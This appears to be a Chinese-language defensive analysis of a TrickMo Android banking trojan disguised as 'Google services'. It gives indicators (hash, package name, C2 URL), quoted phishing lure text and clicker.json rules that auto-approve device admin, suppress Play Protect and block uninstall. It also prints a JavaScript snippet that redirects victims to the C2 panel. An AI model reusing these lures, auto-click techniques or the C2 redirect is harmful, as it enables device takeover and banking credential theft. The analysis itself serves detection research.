# [sample] TrickMo 内置 clicker.json 自动点按与逐字抄袭 Google 描述的银行木马样本分析（11af0da9）

* **攻击类型**：Android 移动银行木马与设备接管（`Google services` 四处标签统一冒用 · 逐字抄袭 Google Play 服务描述 · 伪造 `isAccessibilityTool="true"` · `clicker.json` 规则化自动代点受限设置确认与设备管理激活 · 反卸载恐吓拦截）
* **活跃时间与地区**：2024 年捕获（MalwareBazaar 2022–2026 样本池 · 内置英文、法语、德语、西班牙语、意大利语等多语种教学页面）
* **涉事软件与样本**：
  * **伪装应用与宣称品牌**：桌面名、入口 Activity 标签、无障碍服务标签与 WebView `app_title` 四处统一冒用 `Google services`（教学步骤同时使用 `Google Play services`）
  * **恶意家族**：`TrickMo`
  * **包名**：`consnews.matt960.can`
  * **关键组件**：入口 WebView Activity `consnews.matt960.can.MdaFXbaTi`（配置 `exported`、`noHistory`、`excludeFromRecents`）；无障碍服务 `consnews.matt960.can.mcomOWj1nw2rRdmt`；混淆混入包 `com.dubox.drive`、`com.crunchyroll`、`com.ticket`；未展开模板资源 `assets/MAtN.json`（`5.4 MB`）
  * **C2 与控制面板 URL**：`https://xxxtik.com`
  * **高危权限**：`CALL_PHONE`、`CAMERA`、`PACKAGE_USAGE_STATS`、`PROCESS_OUTGOING_CALLS`、`QUERY_ALL_PACKAGES`、`READ_CONTACTS`、`READ_SMS`、`RECEIVE_SMS`、`RECORD_AUDIO`、`REQUEST_IGNORE_BATTERY_OPTIMIZATIONS`、`REQUEST_INSTALL_PACKAGES`、`SEND_SMS`、`SYSTEM_ALERT_WINDOW`、`WRITE_SETTINGS`、`BIND_ACCESSIBILITY_SERVICE`、`BIND_DEVICE_ADMIN`、`FORCE_STOP_PACKAGES`
  * **样本 SHA-256**：`11af0da9a7c5f65bb098ed52973e814b12eba492fb3615a5fada5d4cc390928d`（APK 体积 `8,950,126` 字节）
  * **样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Android/malicious_samples/payloads/TrickMo_11af0da9a7c5f65b.apk`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：冷启动假加载与图文分步诱导页

* **行为序列与强迫交互**：
  1. 用户点击桌面图标 `Google services` 冷启动入口 Activity `consnews.matt960.can.MdaFXbaTi` 后，容器立即加载本地 `assets/www/index.html`。
  2. 页面首先展示全屏白色背景的 base64 GIF 假加载动画（`<div id="pre_loader">`）持续 `3,000ms`（期间无任何取消或跳过入口）；`DOMContentLoaded` 同时在后台调用 `android.startPushService()`。
  3. 3 秒后假加载动画隐藏，`#main_div` 展示多语言三步无障碍开启教学（`#foAccess`、`#step_1`、`#step_2`、`#step_3`），并内嵌真实系统设置截图 `assets/img_1_english.webp`、`img_2_english.webp`、`img_2_hamburg.webp` 对照演示开关位置（针对 Xiaomi / Samsung 设备自动切换菜单名称）。
  4. 资源文件中同时预置「不开启 Google 服务将导致手机变慢」及应用缺失提示等故障恐吓话术。
* **真实诱骗原话 / 界面文案**：

> **【本地 WebView 引导页英文文案（`assets/www/index.html#L59-L66, #L381-L387`）】**
> * `"Activate Accessibility services for the correct application work."`（请启用无障碍服务以保证应用程序正常运行。）
> * `"Step 1. - Go to Settings / Step 2. - Open the menu \"Downloaded services\" / Step 3. - Activate services for Google Play services"`（第 1 步 前往设置；第 2 步 打开「已下载的服务」菜单；第 3 步 为 Google Play 服务启用该服务。）
> * `"Go to Settings"`（前往设置——页面底部唯一绿色 `#btn1` 按钮默认英文文案；法语分支为 `"Aller aux paramètres"`）
>
> **【预置恐吓式引导素材（`res/values/strings.xml#L39-L52, #L58`）】**
> * `"Please enable the accessibility menu for Google services. This component provides core functionality like authentication to your Google services, synchronized contacts, access to all the latest user privacy settings, and higher quality, lower-powered location based services. Without Google services your phone may be slow."`（请为 Google 服务启用无障碍菜单。该组件提供 Google 服务身份验证、联系人同步、访问最新隐私设置以及更高质量、更低功耗的位置服务等核心功能。没有 Google 服务，你的手机可能会变慢。）
> * `"Enable Google Play services / %1$s won't work unless you enable Google Play services. / Get Google Play services / %1$s won't run without Google Play services, which are missing from your device."`（启用 Google Play 服务 / 除非启用 Google Play 服务，否则 %1$s 无法运行。/ 获取 Google Play 服务 / 设备缺少 Google Play 服务，%1$s 无法运行。）

#### 阶段 2：逐字抄袭 Google 描述与伪造官方无障碍工具属性

* **行为序列与强迫交互**：
  1. 用户点击页面唯一按钮 `#btn1`（`onclick="android.openAccessibilitySettings(true)"`），经 JS 桥直接跳转至系统无障碍设置页 `android.settings.ACCESSIBILITY_SETTINGS`。
  2. 在系统列表与详情页中，该服务的 `android:label` 显示为 `Google services`，`android:description` 直接逐字抄袭 Google Play 服务的官方说明，且 `res/xml/accessibilityservice.xml` 显式声明 `isAccessibilityTool="true"` 以冒充官方无障碍辅助工具、弱化系统警示。
  3. 若用户未授权即返回，WebView 重载后再次执行 `android.isAccessibilityServiceEnabled()`，仍停留在原引导页并继续拉起 `android.startPushService()`，不提供任何「跳过」或「稍后再说」选项。
  4. 在真机 UTG 自动遍历过程中，系统桌面搜索未能直接命中入口而经静态跳转进入 `Gestatedisorder` → `Oa1` → `ZQROwdeKJeAMZp3wrhW7` → `NH` 等混淆 Activity，呈现空白页面并保持应用列表状态。
* **真实诱骗原话 / 界面文案**：

> **【系统无障碍服务详情页描述（`res/values/strings.xml#L30`，逐字抄袭 Google Play 服务官方说明）】**
> * `"This component provides core functionality like authentication to your Google services, synchronized contacts, access to all the latest user privacy settings, and higher quality, lower-powered location based services. Google play services also enhances your app experience. It speeds up offline searches, provides more immersive maps, and improves gaming experiences."`（该组件提供 Google 服务身份验证、联系人同步、访问最新隐私设置以及更高质量、更低功耗的基于位置的服务等核心功能。Google Play 服务还能提升应用体验，加速离线搜索、提供更沉浸的地图和更好的游戏体验。）

![阶段 2 实景（本机实拍）：TrickMo（11af0da9a7c5）真机 8 帧 UTG 序列，展示桌面应用抽屉查找后静态跳转至混淆 Activity Gestatedisorder→Oa1→ZQROwdeKJeAMZp3wrhW7→NH 的运行画面](../../../../assets/samples/android/11af0da9a7c5_utg_storyboard.png)

#### 阶段 3：`clicker.json` 毫秒级自动点按受限设置、Play Protect 与反卸载拦截

* **行为序列与强迫交互**：
  1. 一旦无障碍开关开启，`consnews.matt960.can.mcomOWj1nw2rRdmt` 即依据内置规则文件 `assets/clicker.json`（监控 `com.android.settings`、`com.android.vending`、`com.google.android.packageinstaller`）在用户无触摸情况下代点系统按钮：
     * 触发 `"Activate device admin (ALL LANG) (Samsung, Huawei)"` 规则，精准匹配并点击 Android 13+ 受限设置或设备管理确认控件（`com.android.settings:id/restricted_action|com.android.settings:id/action_button`），自动激活设备管理器；
     * 触发 `"Google Protect Turn On - Cancel"` 规则，自动填写文本并按返回键（`pressBack`）关闭 Google Play Protect 安全扫描提示；
     * 当用户试图停用设备管理器或卸载该应用时，触发 `"Deactivate device admin cancel"` 与 `"uninstall cancel (ENG)"` 规则自动点击取消并返回桌面，同时弹出 `setVar ShowDialog` 注入的假系统恐吓弹窗阻止卸载。
* **真实诱骗原话 / 界面文案**：

> **【卸载拦截恐吓弹窗文案（`assets/clicker.json#L37` `setVar ShowDialog`）】**
> * 标题：`"Settings"`（设置）
> * 正文：`"You are trying to delete an official Android system application. This may lead to complete data loss on the device."`（你正在尝试删除一个官方 Android 系统应用，这可能导致设备上的数据完全丢失。）

#### 阶段 4：跳转远控面板并实施凭据与短信收割

* **行为序列与强迫交互**：
  1. 当 `android.isAccessibilityServiceEnabled()` 返回 `true` 时，WebView 主逻辑（`assets/www/index.html#L434`）立即执行跳转：`window.location.href = "https://xxxtik.com";`。
  2. 随后结合全局无障碍窗口读取与手势模拟能力（`canRetrieveWindowContent=True`、`canPerformGestures=True`、`canTakeScreenshot`）及 `READ_SMS`/`RECEIVE_SMS` 权限，在后台接管目标金融应用覆盖层交互与锁屏 PIN/凭据回传。
* **真实诱骗原话 / 界面文案**：原文未披露远端 `https://xxxtik.com` 运行期下发页面的具体文案。

---

### 真实样本静态逆向与代码对抗特征

* **未加壳明文 DEX 与第三方包名混杂**：样本含 1 个未加壳标准 DEX（`2,618,368` 字节，无商用加壳特征），Manifest 声明 `35` 项权限；DEX 中刻意混入 `com.dubox.drive`、`com.crunchyroll`、`com.ticket` 等第三方应用代码包路径作静态掩护（WebView `addJavascriptInterface` 绑定即隐藏于此类混淆包中）。
* **伪造无障碍工具标记与四处同源命名**：
  * `res/xml/accessibilityservice.xml` 显式声明 `isAccessibilityTool="true"`、`typeAllMask`、`canRetrieveWindowContent`、`canPerformGestures`、`canTakeScreenshot`；
  * 桌面名、入口 Activity `consnews.matt960.can.MdaFXbaTi` 标签、无障碍服务标签与 `index.html` 中 `app_title` 全部统一为 `Google services`，形成完整品牌一致性伪装；入口 Activity 同时设置 `noHistory` 与 `excludeFromRecents`。
* **`clicker.json` 规则化自动点击片段与核心代码锚点**：
  * `assets/clicker.json#L5-L37`：
    * `"Activate device admin (ALL LANG) (Samsung, Huawei)"` → 定位 `"id~": "com.android.settings:id/restricted_action|com.android.settings:id/action_button"` 并执行 `{"id": "pressConfirm", "action": "click"}`；
    * `"Google Protect Turn On - Cancel"` → 执行 `sendText` (`{ruleName}`) 与 `pressBack`；
    * `setVar ShowDialog` → 注入标题 `"Settings"` 与数据丢失恐吓文本拦截卸载；
  * `assets/www/index.html#L434-L437`：
    ```javascript
    if(android.isAccessibilityServiceEnabled()) {
        window.location.href = "https://xxxtik.com";
    } else {
        android.startPushService();
    }
    ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 样本内披露远端控制面板 URL：[https://xxxtik.com](https://xxxtik.com)（本样本静态逆向与真机 UTG 实测源自本地样本库 `MalwareBazaar_2022_2026` 归档，暂无独立第三方公开报告链接）
* **真实下载样本**：
  * **SHA-256**：`11af0da9a7c5f65bb098ed52973e814b12eba492fb3615a5fada5d4cc390928d`
  * **样本总库归档路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Android/malicious_samples/payloads/TrickMo_11af0da9a7c5f65b.apk`
  * **本地磁盘样本与 UTG 实测目录**：[TrickMo__11af0da9a7.apk](file:///c:/my_huawei/端安全检测智能体/无障碍权限诱导攻击/datasets/android/样本库/恶意样本/TrickMo__11af0da9a7.apk) · [TrickMo__11af0da9a7](file:///c:/my_huawei/端安全检测智能体/无障碍权限诱导攻击/调研结果/01_实测应用分析/恶意应用/02_跑通有UTG但未触发无障碍/TrickMo__11af0da9a7)
